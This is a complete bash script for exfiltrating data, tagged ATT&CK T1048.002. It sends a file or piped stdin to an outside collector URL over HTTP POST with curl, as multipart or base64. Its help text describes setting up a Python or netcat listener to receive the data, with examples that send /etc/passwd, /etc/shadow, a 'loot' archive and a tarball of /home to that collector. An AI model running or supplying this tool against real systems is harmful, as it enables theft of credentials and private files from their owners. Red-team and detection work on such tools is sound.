#!/usr/bin/env bash
# ATT&CK: T1048.002 - Exfiltration Over Web Service
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options] <file> <url>

  <file>    File to exfiltrate (use - to read from stdin)
  <url>     Collector URL (e.g. http://10.10.10.10:8080/collect)

Options:
  -n <name>     Form field name for multipart upload (default: file)
  -b            Base64-encode body and send as raw POST instead of multipart
  -H <header>   Extra header (repeatable, e.g. -H "Authorization: Bearer token")
  -t <secs>     Timeout (default: 10)
  -h            Show this help

Receiver setup examples:
  # Python — log POST body to stdout
  python3 -c "
  import http.server, base64
  class H(http.server.BaseHTTPRequestHandler):
      def do_POST(self):
          n = int(self.headers['Content-Length'])
          print(self.rfile.read(n).decode())
          self.send_response(200); self.end_headers()
  http.server.HTTPServer(('0.0.0.0', 8080), H).serve_forever()"

  # netcat — capture raw request
  nc -lvnp 8080

Examples:
  $(basename "$0") /etc/passwd http://10.10.10.10:8080/collect
  $(basename "$0") -b /tmp/loot.tar.gz http://10.10.10.10:8080/collect
  $(basename "$0") -n data -H "X-Token: secret" /etc/shadow http://collector/up
  tar czf - /home | $(basename "$0") - http://10.10.10.10:8080/collect
EOF
    exit 1
}

FIELD_NAME="file"
BASE64=false
TIMEOUT=10
EXTRA_HEADERS=()

while getopts ":n:bH:t:h" opt; do
    case $opt in
        n) FIELD_NAME=$OPTARG ;;
        b) BASE64=true ;;
        H) EXTRA_HEADERS+=(-H "$OPTARG") ;;
        t) TIMEOUT=$OPTARG ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done
shift $((OPTIND - 1))

[[ $# -eq 2 ]] || usage
FILE=$1
URL=$2

if [[ "$FILE" != "-" ]]; then
    [[ -f "$FILE" ]] || { echo -e "${RED}[-] File not found: $FILE${RESET}" >&2; exit 2; }
    echo -e "${YELLOW}[*] Exfiltrating $FILE → $URL${RESET}"
else
    echo -e "${YELLOW}[*] Exfiltrating stdin → $URL${RESET}"
fi

header_args=("${EXTRA_HEADERS[@]+"${EXTRA_HEADERS[@]}"}")

if [[ "$BASE64" == true ]]; then
    echo -e "${YELLOW}[*] Sending base64-encoded body${RESET}"
    if [[ "$FILE" == "-" ]]; then
        encoded=$(base64 -w0)
    else
        encoded=$(base64 -w0 "$FILE")
    fi
    response=$(curl -s -o /dev/null -w "%{http_code}" \
        --max-time "$TIMEOUT" \
        "${header_args[@]}" \
        -X POST \
        --data-urlencode "data=$encoded" \
        "$URL")
else
    if [[ "$FILE" == "-" ]]; then
        response=$(curl -s -o /dev/null -w "%{http_code}" \
            --max-time "$TIMEOUT" \
            "${header_args[@]}" \
            -F "$FIELD_NAME=@-" \
            "$URL")
    else
        response=$(curl -s -o /dev/null -w "%{http_code}" \
            --max-time "$TIMEOUT" \
            "${header_args[@]}" \
            -F "$FIELD_NAME=@$FILE" \
            "$URL")
    fi
fi

if [[ "$response" =~ ^2 ]]; then
    echo -e "${GREEN}[+] Delivered — HTTP $response${RESET}"
else
    echo -e "${RED}[-] Server responded with HTTP $response${RESET}"
    exit 2
fi
